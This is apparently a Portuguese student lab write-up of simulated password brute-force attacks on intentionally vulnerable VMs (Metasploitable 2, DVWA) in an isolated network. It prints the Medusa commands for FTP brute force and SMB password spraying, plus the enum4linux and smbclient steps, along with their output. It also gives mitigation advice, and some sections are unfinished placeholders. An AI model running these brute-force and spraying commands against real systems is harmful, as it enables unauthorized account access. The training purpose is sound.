# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio de código da **DIO**, com o objetivo de
simular cenários de ataque de força bruta em ambiente controlado e isolado,
utilizando **Kali Linux** e a ferramenta **Medusa**, contra alvos vulneráveis
(**Metasploitable 2** e **DVWA**), além de documentar as medidas de prevenção.

> ⚠️ **Aviso legal/ético:** todos os testes deste projeto foram realizados **exclusivamente**
> em máquinas virtuais próprias, em uma rede isolada (host-only), sem qualquer acesso à
> internet ou a sistemas de terceiros. Técnicas de força bruta nunca devem ser aplicadas
> contra sistemas sem autorização explícita.

## Objetivo

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB).
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado.
- Documentar processos técnicos de forma clara e estruturada.
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação.

## Arquitetura do Laboratório

| Máquina        | Papel                | Sistema            | Rede                |
|----------------|-----------------------|---------------------|----------------------|
| Kali Linux     | Atacante (auditor)    | Kali Linux          | Host-only / Interna |
| Metasploitable 2 | Alvo vulnerável     | Linux (Ubuntu based)| Host-only / Interna |
| DVWA           | Alvo web vulnerável   | App web (PHP/MySQL) | Host-only / Interna |

As duas VMs (Kali e Metasploitable 2) foram criadas no **VirtualBox** e conectadas
por uma rede **host-only**, garantindo que o tráfego de ataque fique isolado da
rede real e da internet.

## 1. Configuração do Ambiente

- [x] VirtualBox 7.2.24 instalado, com as VMs **Kali Linux 2026.3** e **Metasploitable 2**.
- [x] Rede host-only criada e configurada em ambas as VMs (adaptador "VirtualBox Host-Only Ethernet Adapter", rede `192.168.56.0/24`).
- [x] Teste de conectividade entre as VMs (`ping`) — 0% de perda de pacotes.
- [ ] DVWA configurado (na própria Metasploitable 2 ou em VM/container separado).

**IPs utilizados neste laboratório:**

| Máquina | IP |
|---|---|
| Kali Linux (atacante) | `192.168.56.102` |
| Metasploitable 2 (alvo) | `192.168.56.101` |

```bash
# Descoberta do IP em cada VM
ip a

# Teste de conectividade do Kali até o alvo
ping -c 3 192.168.56.101
```

Resultado do teste de conectividade:

```
PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=49.8 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=0.963 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=1.08 ms

--- 192.168.56.101 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2040ms
```

Evidências:
- `images/01-vm-kali-importada.png` — VM do Kali Linux importada no VirtualBox.
- `images/02-vm-metasploitable2-criada.png` — VM da Metasploitable 2 criada, com disco `.vmdk` original anexado.
- `images/03-config-rede-hostonly.png` — Configuração do adaptador de rede host-only.
- `images/04-metasploitable2-ip.png` — IP da Metasploitable 2 (`ip a`).
- `images/05-kali-ping-metasploitable2.png` — Teste de conectividade (ping) do Kali até o alvo.

## 1.1 Varredura de Portas e Serviços (Nmap)

Com as duas VMs na mesma rede host-only, foi feita uma varredura de portas e
versões de serviço no alvo, para identificar os pontos de entrada disponíveis:

```bash
nmap -sV 192.168.56.101
```

Resultado (resumo das portas relevantes para este desafio):

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | ftp | vsftpd 2.3.4 |
| 22/tcp | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 23/tcp | telnet | Linux telnetd |
| 80/tcp | http | Apache httpd 2.2.8 (Ubuntu) DAV/2 |
| 139/tcp, 445/tcp | netbios-ssn | Samba smbd 3.X - 4.X (workgroup: WORKGROUP) |
| 3306/tcp | mysql | MySQL 5.0.51a-3ubuntu5 |

A partir desse mapeamento, os alvos escolhidos para os testes de força bruta
foram: **FTP (21)** para o ataque com Medusa, **HTTP (80)** para o formulário
de login do DVWA, e **SMB (139/445)** para enumeração e password spraying.

Evidência: `images/06-nmap-scan-alvo.png`

## 2. Criação de Wordlists

Wordlists simples foram criadas para simular listas de usuários e senhas comuns,
representativas de más práticas (senhas fracas, previsíveis ou reaproveitadas).

Arquivos criados na VM Kali, em `~/bruteforce/` (replicados neste repositório em `wordlists/`):

```bash
# Wordlist de usuários
printf "msfadmin\nadmin\nuser\nroot\n" > usuarios.txt

# Wordlist de senhas
printf "msfadmin\n123456\npassword\ntoor\nadmin123\n" > senhas.txt
```

> **Nota prática:** evite usar `cat > arquivo << EOF ... EOF` em terminais com
> colagem (paste) de múltiplas linhas — em alguns emuladores de terminal isso
> gera problemas de "bracketed paste" e o heredoc fica travado. Usar `printf`
> ou `echo` em um único comando por linha é mais confiável.

Evidência: `images/08-wordlist-usuarios.png` / `images/09-wordlist-senhas.png`

## 3. Ataque de Força Bruta em FTP

Com o serviço FTP (vsftpd 2.3.4) identificado na varredura nmap (porta 21),
foi executado o ataque de força bruta com Medusa, combinando as wordlists
`usuarios.txt` e `senhas.txt`:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
```

**Resultado observado:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

- **Credencial válida encontrada:** `msfadmin` / `msfadmin`.
- Foram testadas 20 combinações (4 usuários × 5 senhas); a credencial correta
  foi identificada já na primeira tentativa de usuário.
- As demais 19 combinações falharam normalmente (comportamento esperado).
- O Medusa concluiu o teste sem bloqueio de conta ou qualquer limitação de
  tentativas por parte do serviço — o que evidencia a ausência de proteção
  contra força bruta nesse FTP (sem rate limiting, sem lockout), reforçando a
  recomendação de mitigação da seção 8.

Evidência: `images/07-medusa-ataque-ftp.png`

## 4. Ataque de Força Bruta em Formulário Web (DVWA)

*(preencha com o que você realmente executou)*

Identificação dos campos do formulário de login (usuário, senha, nome dos parâmetros,
mensagem de erro de login inválido) via inspeção do HTML/Burp/DevTools.

```bash
medusa -h <IP_DO_ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY_SIGNAL:"login.php"
```

> Ajuste os parâmetros do módulo `http`/`web-form` conforme a versão do Medusa e
> a estrutura real do formulário do DVWA utilizado.

- Resultado observado:
- Observações:

Evidência: `images/04-ataque-dvwa.png`

## 5. Enumeração SMB e Password Spraying

### 5.1 Listagem anônima de compartilhamentos

```bash
smbclient -L //192.168.56.101/ -N
```

**Resultado:** `Anonymous login successful` — o servidor aceitou sessão nula
(sem usuário/senha) e listou todos os compartilhamentos disponíveis:

| Sharename | Tipo | Comentário |
|---|---|---|
| print$ | Disk | Printer Drivers |
| tmp | Disk | oh noes! |
| opt | Disk | |
| IPC$ | IPC | IPC Service (Samba 3.0.20-Debian) |
| ADMIN$ | IPC | IPC Service (Samba 3.0.20-Debian) |

> **Observação:** permitir sessão nula (anonymous login) em SMB já é, por si
> só, uma falha de configuração grave — qualquer pessoa na rede consegue
> enumerar compartilhamentos sem nenhuma credencial.

Evidência: `images/10-smbclient-listagem-anonima.png`

### 5.2 Enumeração de usuários (RID cycling)

Como a sessão nula foi aceita, foi possível também enumerar as contas de
usuário do sistema via `enum4linux`, sem nenhuma credencial:

```bash
enum4linux -U 192.168.56.101
```

**Resultado:** lista completa de usuários do sistema, incluindo a conta
`msfadmin` (RID `0xbb8`), `root`, `service`, `ftp`, `irc`, `sync`, `backup`,
entre outras contas de serviço do Linux.

Evidência: `images/11-enum4linux-usuarios-1.png`, `images/12-enum4linux-usuarios-2.png`, `images/13-enum4linux-usuarios-3.png`

A partir dessa lista, foi criada uma wordlist de usuários mais enxuta para o
password spraying:

```bash
printf "msfadmin\nroot\nservice\nuser\nftp\nirc\nsync\nbackup\n" > usuarios_smb.txt
```

Evidência: `images/14-wordlist-usuarios-smb.png`

### 5.3 Password Spraying

Técnica de **password spraying**: uma única senha testada contra vários
usuários (em vez de muitas senhas contra um único usuário), reduzindo o
risco de bloqueio de conta por tentativas repetidas no mesmo login.

```bash
medusa -h 192.168.56.101 -U usuarios_smb.txt -p msfadmin -M smbnt
```

**Resultado observado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

- **Credencial válida encontrada:** `msfadmin` / `msfadmin` (a mesma do FTP —
  reuso de senha entre serviços, outra má prática comum).
- O Medusa reportou acesso permitido ao compartilhamento administrativo
  `ADMIN$`.

Evidência: `images/15-medusa-password-spraying-smb.png`

### 5.4 Validação de Acesso via Smbclient

```bash
smbclient //192.168.56.101/ADMIN$ -U msfadmin%msfadmin
```

Resultado: autenticação aceita, porém listagem de arquivos negada
(`NT_STATUS_NETWORK_ACCESS_DENIED`) — a credencial é válida para o serviço
SMB, mas o compartilhamento `ADMIN$` tem permissões próprias que impediram a
listagem de arquivos nesse caso.

Evidência: `images/16-smbclient-admin-acesso-negado.png`

Testando a mesma credencial em outro compartilhamento identificado na
listagem anônima (`tmp`):

```bash
smbclient //192.168.56.101/tmp -U msfadmin%msfadmin
```

```
smb: \> ls
  .                                   D        0  Sat Dec 19 13:48:15 2026
  ..                                 DR        0  Sun May 20 15:36:12 2012
  .ICE-unix                          DH        0  Sat Dec 19 13:09:20 2026
  .X11-unix                          DH        0  Sat Dec 19 13:10:32 2026
  .X0-lock                           HR       11  Sat Dec 19 13:10:32 2026
  4819.jsvc_up                        R        0  Sat Dec 19 13:11:26 2026
```

**Acesso validado com sucesso:** a credencial encontrada no password
spraying permitiu listar arquivos reais do sistema de arquivos do alvo via
SMB, confirmando que o comprometimento é real e não apenas uma falsa
indicação da ferramenta de ataque.

Evidência: `images/17-smbclient-tmp-acesso-validado.png`

## 6. Validação de Acesso

A validação de acesso para o cenário SMB está detalhada na seção **5.4**
acima: a credencial `msfadmin:msfadmin`, encontrada via password spraying,
foi usada com sucesso em `smbclient` para listar arquivos reais no
compartilhamento `tmp` do alvo, confirmando o comprometimento.

A validação de acesso para o cenário FTP (seção 3) e para o DVWA (seção 4)
será adicionada conforme essas etapas forem concluídas.

## 7. Conceitos

**Brute force (força bruta):** tentativa sistemática de todas as combinações
possíveis de usuário/senha (ou de uma wordlist) até encontrar uma credencial válida.

**Password spraying:** variação do brute force em que se testa **uma senha comum**
contra **muitos usuários**, em vez de muitas senhas contra um usuário só — reduz o
risco de bloqueio de conta por tentativas excessivas no mesmo login.

**Dictionary attack (ataque de dicionário):** uso de uma lista pré-definida de
senhas prováveis (wordlist), em vez de combinações puramente aleatórias.

## 8. Recomendações de Mitigação

- Política de senhas fortes (tamanho mínimo, complexidade, proibição de senhas comuns).
- Autenticação multifator (MFA) em todos os serviços expostos.
- Bloqueio/atraso progressivo de conta após N tentativas falhas (account lockout).
- Rate limiting e CAPTCHA em formulários de login web.
- Desabilitar ou restringir serviços legados/sem criptografia (FTP, Telnet) por IP/VPN.
- Monitoramento e alertas de logs (SIEM) para múltiplas tentativas de login falhas.
- Segmentação de rede e princípio do menor privilégio para contas de serviço.
- Rotação de credenciais e eliminação de usuários/senhas padrão de fábrica.

## 9. Ferramentas Utilizadas

- **Kali Linux** — distribuição para testes de segurança.
- **Medusa** — ferramenta de força bruta paralela para múltiplos serviços.
- **Nmap** — varredura de portas e identificação de serviços.
- **Metasploitable 2** — máquina intencionalmente vulnerável.
- **DVWA (Damn Vulnerable Web Application)** — aplicação web intencionalmente vulnerável.
- **VirtualBox** — virtualização das VMs em rede host-only isolada.

## 10. Estrutura do Repositório

```
.
├── README.md
├── images/        # capturas de tela organizadas do processo
├── wordlists/      # wordlists de usuários e senhas utilizadas
└── scripts/        # scripts auxiliares (se houver)
```

## 11. Conclusão

*(escreva sua reflexão final: o que aprendeu, dificuldades encontradas,
e a importância de testar isso apenas em ambientes autorizados)*

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](https://github.com/jmk-foofus/medusa)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
